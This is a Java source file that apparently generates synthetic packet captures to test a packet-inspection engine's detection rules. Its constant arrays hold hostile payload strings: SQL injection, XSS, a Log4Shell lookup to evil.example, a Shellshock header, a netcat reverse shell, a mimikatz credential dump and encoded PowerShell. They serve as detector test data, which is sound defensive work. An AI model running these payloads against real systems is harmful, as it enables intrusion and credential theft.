package com.paradpi.bench;

import com.paradpi.model.FlowKey;
import com.paradpi.pcap.FrameBuilder;
import com.paradpi.pcap.PcapReader;
import com.paradpi.pcap.PcapWriter;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.Random;

/**
 * Generates a synthetic but realistic-looking PCAP file, so we can test and benchmark
 * without downloading real traffic.
 *
 * <ul>
 *   <li>Many flows between client addresses 10.x.x.x and 50 servers 192.168.1.x.</li>
 *   <li>Services: HTTP (TCP 80), HTTPS (TCP 443), DNS (UDP 53), SSH (TCP 22), FTP (TCP 21).</li>
 *   <li>Packets go in both directions (requests and replies), which exercises the
 *       symmetric flow hash.</li>
 *   <li>A configurable percentage of client→server packets carries an attack string
 *       that one of the default rules looks for.</li>
 *   <li>Optional "noise": a few ARP, IPv6 and malformed frames, which must be counted
 *       as skipped / malformed and must never crash the reader.</li>
 * </ul>
 * The same seed always produces the same file (useful for repeatable benchmarks).
 */
public final class SyntheticPcapGenerator {

    /** Settings for one generated file. */
    public static final class Config {
        public long packets = 100_000;
        public int flows = 5_000;
        /** Percentage (0-100) of client→server packets that carry an attack string. */
        public double maliciousPercent = 5.0;
        public long seed = 42;
        /** Add ARP / IPv6 / malformed frames (about 1% of frames). */
        public boolean noise = true;
    }

    /** What was written, for printing a short summary. */
    public static final class Summary {
        public long framesWritten;
        public long maliciousPackets;
        public long noiseFrames;
        public long bytesWritten;

        @Override
        public String toString() {
            return framesWritten + " frames (" + maliciousPackets + " with attack strings, "
                    + noiseFrames + " noise frames), " + (bytesWritten / 1024 / 1024) + " MB";
        }
    }

    // Attack strings per service. Each one is matched by a rule in rules/default.rules.
    private static final String[] HTTP_ATTACKS = {
        "GET /../../etc/passwd HTTP/1.1", "id=1 UNION SELECT username,password FROM users",
        "q=<script>alert(1)</script>", "user=admin' or '1'='1", "id=5; DROP TABLE orders",
        "X-Api: ${jndi:ldap://evil.example/a}", "User-Agent: () { :;}; /bin/sh -c id",
        "User-Agent: sqlmap/1.7", "User-Agent: Nikto/2.5", "GET /.git/config HTTP/1.1",
        "<?php eval(base64_decode('ZWNobyAx')); ?>", "GET /wp-admin/install.php HTTP/1.1",
        "cmd=cmd.exe /c whoami", "login=bob&password=hunter2",
    };
    private static final String[] DNS_ATTACKS = {
        "dnscat.tunnel.example", "xn--80ak6aa92e.example", "abcdefgh.onion",
    };
    private static final String[] ANY_PORT_ATTACKS = {
        "powershell -enc SQBFAFgA", "mimikatz sekurlsa::logonpasswords",
        "nc -e /bin/bash 10.9.9.9 4444", "-----BEGIN RSA PRIVATE KEY-----",
    };

    // Harmless words for HTTP-like text payloads (chosen so they do not contain rule patterns).
    private static final String[] WORDS = {
        "the", "quick", "brown", "fox", "lorem", "ipsum", "dolor", "amet", "page", "index",
        "image", "style", "content", "length", "accept", "encoding", "gzip", "keep", "alive",
        "session", "token", "cache", "control", "public", "max", "age", "json", "html", "home",
        "news", "sports", "weather", "search", "results", "item", "price", "cart", "checkout",
    };
